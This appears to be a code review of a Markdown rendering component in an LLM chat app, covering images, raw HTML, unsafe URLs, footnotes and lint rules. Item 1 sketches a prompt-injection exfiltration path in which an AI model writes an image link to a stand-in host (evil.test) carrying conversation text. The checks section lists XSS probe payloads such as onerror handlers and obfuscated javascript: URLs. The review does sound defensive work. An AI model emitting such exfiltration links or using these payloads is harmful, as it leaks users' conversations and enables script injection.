# Step 3 review, round 1

VERDICT: CHANGES REQUESTED

`pnpm code-check` (run by the reviewer, unpiped): exit 0, no warnings. Tests: use-cases 119,
components 24, adapters 65, widgets 17, features 40, apps/web 25, all pass.

## should-fix

1. **`packages/components/markdown/Markdown.tsx:122-126`: Markdown images load remote URLs
   automatically.** `![a cat](https://example.com/cat.png)` renders
   `<img alt="a cat" src="https://example.com/cat.png">` (reviewer probe). The image is fetched as
   soon as the Reply streams in, with no click. In an LLM chat this is the standard exfiltration
   channel: text injected into the Assistant's context gets it to write
   `![](https://evil.test/?q=<conversation text>)`, and the browser sends the data out. Nothing in
   the plan asks for images, and the deviations don't record this choice. Fix: disallow `img`
   (`disallowedElements={["img"]}`, or an `img` override that shows the alt text or a plain link),
   then add a test such as "shows a Markdown image as its alt text, not an image". Or record the
   decision and its risk under "Step 3 deviations".

2. **Deviation "raw HTML is dropped with `skipHtml`": it silently changes what people wrote.**
   The Transcript will render every text Part through `<Markdown>`, User Messages included (plan,
   Widgets). A User who types "How do I use a <form> here?" sees "How do I use a here?", and an
   Assistant Reply that says "wrap it in a <div>" loses the tag. `<script>…</script>` on its own
   line disappears entirely. react-markdown's default (`skipHtml={false}`, with no `rehype-raw`)
   is just as safe, since it never creates elements from HTML. It shows the tags as literal text,
   as the step 3 red run "skipHtml={false}" confirms. The plan's requirement, "no raw HTML", is met
   either way. The deviation picks the lossy option without saying why. Fix: keep the default and
   change the test to assert the tags appear as text (`getByText("Some <b>big</b> …")`) with no
   `strong` or `img` elements. Or record why dropping is preferred.

## nit

3. **`Markdown.tsx:60-76`: in-page links open a new tab.** `[h](#top)` and GFM footnotes
   (`Text[^1]`) render `<a href="#user-content-fn-1" target="_blank">`. Clicking a footnote
   reference opens a second copy of the app at `/#user-content-fn-1` instead of scrolling. Give
   `#…` hrefs no `target`/`rel`. Separately, with several Messages each using `[^1]`, the footnote
   ids (`footnote-label`, `user-content-fn-1`) repeat across the Transcript. Worth noting for step 4.
4. **`Markdown.tsx:60`: `MarkdownLink` drops the link title.** `[x](https://a.test "Docs")` loses
   its `title` because only `href` and `children` are passed on.
5. **`.docs/ARCHITECTURE.md:365`: the Enforcement list wasn't updated.** It still names only
   `@tiptap/*` as components-only. Add `react-markdown` / `remark-gfm`.
6. **Test gaps (`markdown.test.tsx`).** No test covers `data:` URLs, autolinks, or HTML `<a>` /
   `<iframe>`. The current mechanisms handle all of them (see probe below), so these tests would
   only guard against regressions. Header alignment (`--:`) isn't asserted either.

## Checked and fine

- **Raw HTML is never rendered (reviewer probe in a scratch copy, rendering each payload and
  dumping `innerHTML`):** `<img src=x onerror=…>` → nothing; inline → `Hi  there`. `<iframe>`
  (block and inline with `srcdoc`) → nothing. `<a href="javascript:…">x</a>` → plain `x`. `<svg
onload>` and `<style>` → nothing. `window.__pwned` stayed undefined.
- **Unsafe URLs:** `[x](javascript:alert(1))`, mixed-case `JaVaScRiPt:`, entity-encoded
  `&#106;avascript:`, `[x](data:text/html,…)`, `vbscript:`, reference-style `[r]: javascript:…`,
  and the autolinks `<javascript:alert(1)>` and `<data:text/html,hi>` all render as `<span>x</span>`
  with no `<a>`. `![alt](javascript:…)` renders `<img alt>` with no `src`. `https`, `www.` (GFM),
  `mailto:` and relative links render as links with `target="_blank" rel="noopener noreferrer"`.
- **Biome:** I read all of `biome.jsonc`. The Markdown pattern appears in all three overrides that
  ban `@tiptap/**` (apps+packages, widgets+features, use-cases+adapters) and is missing only from
  the components override. Probe: prepended `import "react-markdown"; import "remark-gfm/lib";` to
  `packages/widgets/note-list/NoteList.tsx`, `packages/features/notes/Notes.tsx`,
  `apps/web/src/routes.tsx`, `packages/use-cases/chat/ports.ts` and (control)
  `packages/components/confirm-dialog/ConfirmDialog.tsx`. `biome lint` reported 8
  `noRestrictedImports` errors with the Markdown message, two in each non-components file and none
  in components. I restored the files from backups; `git diff --quiet` on them exits 0 and
  `git status` shows only the step's changes.
- **Layering:** `Markdown.tsx` imports only `@chakra-ui/react`, `react` (type), `react-markdown`
  and `remark-gfm`. No use-cases, no context, no IO, no domain words. Exported through `index.ts`.
  Catalog entries are pinned, the deps are `catalog:` in components only, and the lockfile diff
  only adds packages (components importer).
- **Tests** query by role and name (`heading` with level, `list`/`listitem`, `code`, `strong`,
  `emphasis`, `link`, `table`/`columnheader`/`cell`, `deletion`, `paragraph`), with no test ids or
  mocks, and are named for behaviour.
- **Red-test spot-check (3 entries, scratch copy, file restored and `cmp`-identical afterwards):**
  `urlTransform={(url) => url}` → "shows a javascript: link as plain text" fails (`found <a`).
  `skipHtml={false}` → "never renders HTML from the source" fails
  (`Cannot find … getByText('Some big bold text.')`). `scope="col"` removed → the tables test
  fails (`Cannot find … columnheader { name: 'Item' }`). All match `red-tests.md`. `red-runs.log`
  shows real failures for the other entries.
- **`markdown-sample.png`** renders sensibly: heading levels, inline code, a nested list inside an
  ordered list, strikethrough, a blockquote with a left rule, a shaded code block, a bordered table
  with the right-aligned Qty column, raw tags dropped, the `javascript:` link as plain text, and
  the cursor on its own line (as the deviation says).
- **Other deviations:** new-tab links (accepted, apart from nit 3), `scope="col"` (accepted;
  correct semantics), cursor as a sibling block (accepted for now; step 4 may want it inline).
